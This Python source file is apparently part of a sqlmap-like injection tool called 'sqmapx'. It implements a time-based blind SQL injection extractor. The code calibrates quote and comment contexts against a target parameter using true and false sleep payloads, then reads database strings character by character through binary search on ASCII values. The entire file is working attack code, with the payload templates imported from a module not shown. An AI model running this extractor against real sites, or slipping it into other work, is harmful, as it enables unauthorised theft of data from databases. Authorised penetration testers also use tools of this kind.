from typing import Optional
from loguru import logger as log
from sqmapx.core.dbms import DBMS
from sqmapx.core.extractor import QUOTE_CONTEXTS


class TimeExtractor:
    def __init__(self, requester, method, url, param, params, dbms_name,
                 sleep_seconds: int = 2, baseline: float = 0.0):
        self.req = requester
        self.method = method
        self.url = url
        self.param = param
        self.params = params
        self.dbms = DBMS(dbms_name or "sqlite")
        self.sleep_seconds = sleep_seconds
        self.baseline = baseline
        self.threshold = 1.0
        self.base_value = ""
        self.quote_char = "'"
        self.comment = "--"
        self.max_len = 200

    async def _send(self, payload: str) -> Optional[float]:
        p = dict(self.params)
        p[self.param] = payload
        if self.method == "GET":
            r = await self.req.request("GET", self.url, params=p)
        else:
            r = await self.req.request(self.method, self.url, data=p)
        return r["elapsed"] if r is not None else None

    async def _check(self, sql: str) -> bool:
        payload = self.dbms.sleep_payload(
            self.base_value, sql, self.sleep_seconds, self.quote_char, self.comment
        )
        for attempt in range(3):
            elapsed = await self._send(payload)
            if elapsed is not None:
                log.debug(
                    f"[time-dbg] payload={payload[:120]} "
                    f"elapsed={elapsed:.2f} threshold={self.threshold:.2f}"
                )
                return elapsed > self.threshold
            log.debug(f"Time extraction request failed (attempt {attempt + 1}/3): {payload[:60]}")
        raise RuntimeError("Target became unreachable during time-based extraction")

    async def calibrate(self) -> bool:
        for quote_char, comment in QUOTE_CONTEXTS:
            for base in ["1", "2", "3"]:
                p = dict(self.params)
                p[self.param] = base
                r = (await self.req.request("GET", self.url, params=p) if self.method == "GET"
                     else await self.req.request(self.method, self.url, data=p))
                if not r:
                    continue

                self.base_value = base
                self.quote_char = quote_char
                self.comment = comment
                self.baseline = r["elapsed"]
                self.threshold = max(1.0, self.baseline + self.sleep_seconds * 0.5)

                t_payload = self.dbms.sleep_payload(base, "1=1", self.sleep_seconds, quote_char, comment)
                f_payload = self.dbms.sleep_payload(base, "1=2", self.sleep_seconds, quote_char, comment)

                t_elapsed = await self._send(t_payload)
                f_elapsed = await self._send(f_payload)
                if t_elapsed is None or f_elapsed is None:
                    continue

                log.debug(
                    f"[time-dbg] base='{base}' quote='{quote_char}' "
                    f"true={t_elapsed:.2f}s false={f_elapsed:.2f}s threshold={self.threshold:.2f}"
                )

                if t_elapsed > self.threshold and f_elapsed < self.threshold:
                    log.success(
                        f"[time] calibrated with base='{base}' quote='{quote_char}': "
                        f"sleep={t_elapsed:.2f}s baseline={f_elapsed:.2f}s"
                    )
                    return True

        log.warning("Calibration failed on all base values and quote contexts")
        return False

    async def _extract_char(self, expr: str, pos: int) -> Optional[str]:
        sub = self.dbms.substr(expr, pos, 1)
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            sql = f"{self.dbms.ascii_expr(sub)} > {mid}"
            if await self._check(sql):
                lo = mid + 1
            else:
                hi = mid
        if lo < 32 or lo > 126:
            return None
        return chr(lo)

    async def extract_string(self, expr: str, max_len: int = None) -> str:
        if max_len is None:
            max_len = self.max_len
        result = []
        for pos in range(1, max_len + 1):
            sql_len = f"LENGTH({expr}) >= {pos}"
            if self.dbms.name == "mssql":
                sql_len = f"LEN({expr}) >= {pos}"
            if not await self._check(sql_len):
                break
            ch = await self._extract_char(expr, pos)
            if ch is None:
                break
            result.append(ch)
            log.info(f"[time] pos {pos}: '{ch}' -> {''.join(result)}")
        return "".join(result)
